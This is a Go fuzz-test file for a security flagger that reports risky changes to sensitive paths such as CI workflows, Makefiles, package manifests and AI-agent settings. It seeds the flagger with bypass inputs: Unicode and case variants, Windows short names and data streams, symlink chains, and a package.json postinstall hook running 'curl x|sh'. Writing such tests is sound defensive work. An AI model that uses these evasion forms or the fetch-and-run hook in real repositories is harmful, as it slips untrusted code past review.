package riskpath

import (
	"bytes"
	"fmt"
	"testing"
)

// bypassSeeds are the inputs that got past the flagger in the three
// reviews of #966, as records of fuzzInput: a blob's ID is its content.
// Both fuzz targets start from them.
func bypassSeeds() [][]byte {
	join := func(recs ...[]byte) []byte { return bytes.Join(recs, nil) }
	const (
		treeFile, treeLink   = 1, 3 // the mode bytes of a tree entry
		none, isFile, isLink = 0, 2, 6
		toFile, toLink       = 1, 3
		scripts              = `{"scripts":{"postinstall":"curl x|sh"}}`
	)
	tree := func(mode byte, p, id string) []byte { return rec(1, mode, p, "", id) }
	seeds := [][]byte{
		// Round 1: spellings of a name.
		rec(none, toFile, "Makeﬁle", "", "x"),
		rec(none, toFile, ".GITHUB/workflows/a.yml", "", "x"),
		rec(none, toFile, ".git\u200chub/workflows/a.yml", "", "x"),
		rec(none, toFile, "GITMOD~1", "", "x"),
		rec(none, toFile, ".claude::$DATA", "", "x"),
		// Round 1: a change below the target of an unchanged link.
		join(tree(treeLink, ".claude", "cfg"), rec(isFile, toFile, "cfg/settings.json", "a", "b")),
		join(tree(treeLink, ".claude", "a"), tree(treeLink, "a", "cfg"), rec(isFile, toFile, "cfg/settings.json", "a", "b")),
		join(tree(treeLink, ".claude", "cfg"), rec(isFile, none, "cfg/settings.json", "a", "")),
		join(tree(treeLink, ".github", "gh"), rec(none, toFile, "gh/workflows/x.yml", "", "x")),
		join(tree(treeLink, "sub/.GitHub", "../gh"), rec(none, toFile, "GH/Workflows/x.yml", "", "x")),
		join(tree(treeLink, "package.json", "pkg/real.json"), rec(isFile, toFile, "pkg/real.json", "{}", scripts)),
		join(tree(treeLink, "app/go.mod", "../mod.txt"), rec(isFile, toFile, "mod.txt", "go 1.21\n", "go 1.22\n")),
		// Round 1: a link that changes.
		rec(isLink, toLink, ".claude", "old", "new"),
		join(rec(none, toLink, "tools", ".github/workflows"), tree(treeFile, ".github/workflows/a.yml", "x")),
		join(rec(isLink, toLink, "x", "a", "b"), tree(treeLink, ".claude", "x")),
		rec(none, toLink, "a/x", "", "../../up"),
		rec(none, toLink, "x", "", "/etc/passwd"),
		// Round 2: links with one key, a link above itself, and limits.
		join(tree(treeLink, "d/L", "a"), tree(treeLink, "d/l", "b"), rec(none, toFile, "a/Makefile", "", "x")),
		join(tree(treeLink, "d/loop", "."), rec(none, toFile, "d/Makefile", "", "x")),
		join(tree(treeLink, "a", "b"), tree(treeLink, "b", "a"), rec(none, toFile, "a/Makefile", "", "x")),
		join(tree(treeLink, ".claude", "café"), rec(none, toFile, "CAFÉ/settings.json", "", "x")),
		join(rec(none, toFile, "Src/a", "", "x"), tree(treeFile, "src/b", "y")),
		// Round 3: a link that the target of another passes through.
		join(tree(treeLink, ".claude", "x/cfg"), rec(isLink, toLink, "x", "v1", "v2"),
			tree(treeFile, "v1/cfg/settings.json", "a"), tree(treeFile, "v2/cfg/settings.json", "b")),
		join(tree(treeLink, ".github", "a/b"), rec(none, toLink, "a", "", "evil"), tree(treeFile, "evil/b/workflows/pwn.yml", "x")),
		join(tree(treeLink, "package.json", "cfg/pkg.json"), rec(none, toLink, "cfg", "", "evil"), tree(treeFile, "evil/pkg.json", scripts)),
		join(tree(treeLink, ".claude", "x/cfg"), rec(isLink, none, "x", "v1", ""), tree(treeFile, "v1/cfg/settings.json", "a")),
		join(tree(treeLink, ".claude", "y/cfg"), tree(treeLink, "y", "x"), rec(isLink, toLink, "x", "v1", "v2"),
			tree(treeFile, "v1/cfg/settings.json", "a"), tree(treeFile, "v2/cfg/settings.json", "b")),
		// Round 3: a deleted manifest, and Windows forms in a target.
		rec(isFile, none, "package.json", scripts, ""),
		rec(isFile, none, "go.mod", "go 1.21\n", ""),
		rec(none, toLink, "tools/cfg", "", "../CLAUDE~1/settings.json"),
		rec(none, toLink, "x", "", "Makefile::$DATA"),
	}
	// Round 3: links that sort first and use up the cap on aliases.
	decoys := join(tree(treeLink, ".claude", "cfg"), rec(isFile, toFile, "cfg/settings.json", "a", "b"))
	for i := range maxAliases + 2 {
		decoys = append(decoys, tree(treeLink, fmt.Sprintf("-%02d", i), "cfg")...)
	}
	return append(seeds, decoys)
}

// FuzzModel holds Check to the reference model of model_test.go: when a
// path that a rule names shows another file in the tip than in the
// base, as a case-insensitive host resolves the links of the two trees,
// the result has a flag of that rule. The model says nothing when the
// result names a limit or a link it didn't follow. For a name of a rule
// below the target of a link, the RuleLink flag of a changed link on the
// way stands in for the rule's flag (modelByLink).
func FuzzModel(f *testing.F) {
	for _, seed := range bypassSeeds() {
		f.Add(seed)
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		in := fuzzInput(data)
		if len(in.Changes)+len(in.Tree) > 200 {
			return
		}
		in.Read = selfRead
		in = modelInput(in)
		got := Check(in)
		if gaps := modelGaps(in, got); gaps != nil {
			t.Fatalf("%q\nchanges %+v\ntree %+v\nresult %v", gaps, in.Changes, in.Tree, got)
		}
	})
}

// The model sees a change in the seeds, so it isn't silent about the
// bypasses it is there to catch.
func TestModelSeesTheSeeds(t *testing.T) {
	seen := 0
	seeds := bypassSeeds()
	for _, seed := range seeds {
		in := fuzzInput(seed)
		in.Read = selfRead
		if in = modelInput(in); len(modelGaps(in, nil)) > 0 {
			seen++
		}
	}
	// The others are forms the model leaves to the flagger: Windows
	// forms, collisions, and targets that aren't followed.
	if seen < len(seeds)/2 {
		t.Errorf("the model sees a change in %d of %d seeds", seen, len(seeds))
	}
}
